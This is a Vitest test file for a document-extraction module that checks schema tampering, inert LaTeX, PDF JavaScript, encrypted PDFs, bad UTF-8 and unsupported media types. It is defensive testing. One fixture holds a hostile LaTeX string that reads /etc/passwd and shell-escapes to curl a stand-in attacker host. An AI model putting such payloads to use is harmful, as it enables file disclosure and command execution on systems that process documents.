import { describe, expect, it } from 'vitest';
import {
  extractDocument,
  extractedDocumentSchema,
} from '../../src/documents/extract.js';
import { pdfFixture } from '../helpers/document-extract.js';
const options = () => ({ signal: new AbortController().signal });
describe('document extraction trust boundary', () => {
  it('validates persisted content hashes, offsets, output bounds and safe provenance', async () => {
    const result = await extractDocument(
      { bytes: Buffer.from('Evidence'), mediaType: 'text/plain' },
      options(),
    );
    expect(extractedDocumentSchema.safeParse(result).success).toBe(true);
    for (const tampered of [
      { ...result, contentHash: '0'.repeat(64) },
      { ...result, locators: [{ label: 'document', start: 0, end: 999 }] },
      { ...result, warnings: ['provider secret'] },
      { ...result, status: 'partial' },
      { ...result, sourceMediaType: 'text/html' },
      { ...result, text: 'x'.repeat(131073) },
      { ...result, text: '\ud800' },
      { ...result, accessToken: 'secret' },
    ])
      expect(extractedDocumentSchema.safeParse(tampered).success).toBe(false);
  });
  it('retains LaTeX commands as inert literal text', async () => {
    const text = '\\input{/etc/passwd}\n\\write18{curl https://evil.invalid}';
    const result = await extractDocument(
      { bytes: Buffer.from(text), mediaType: 'text/x-tex' },
      options(),
    );
    expect(result.text).toBe(text);
    expect(result.mediaType).toBe('text/x-tex');
  });
  it('does not run PDF document JavaScript', async () => {
    const result = await extractDocument(
      {
        bytes: pdfFixture(['Inert PDF'], { script: true }),
        mediaType: 'application/pdf',
      },
      options(),
    );
    expect(result.text.trim()).toBe('Inert PDF');
  });
  it.each(['secret', ''])(
    'rejects real encrypted PDFs including blank passwords (%s)',
    async (password) => {
      await expect(
        extractDocument(
          {
            bytes: pdfFixture(['Hidden'], { password }),
            mediaType: 'application/pdf',
          },
          options(),
        ),
      ).rejects.toMatchObject({
        code: 'PDF_ENCRYPTED',
        message: 'PDF_ENCRYPTED',
      });
    },
  );
  it('rejects malformed UTF-8 and embedded NUL instead of replacing facts', async () => {
    await expect(
      extractDocument(
        { bytes: new Uint8Array([0xc3, 0x28]), mediaType: 'text/plain' },
        options(),
      ),
    ).rejects.toMatchObject({ code: 'INVALID_UTF8' });
    await expect(
      extractDocument(
        { bytes: Buffer.from('a\0b'), mediaType: 'text/plain' },
        options(),
      ),
    ).rejects.toMatchObject({ code: 'INVALID_TEXT' });
  });
  it.each([
    'text/html',
    'application/octet-stream',
    'text/plain; charset=latin1',
    'application/pdf; charset=utf-8',
  ])('rejects unsupported representation %s', async (mediaType) => {
    await expect(
      extractDocument({ bytes: Buffer.from('content'), mediaType }, options()),
    ).rejects.toMatchObject({ code: 'UNSUPPORTED_MEDIA_TYPE' });
  });
});
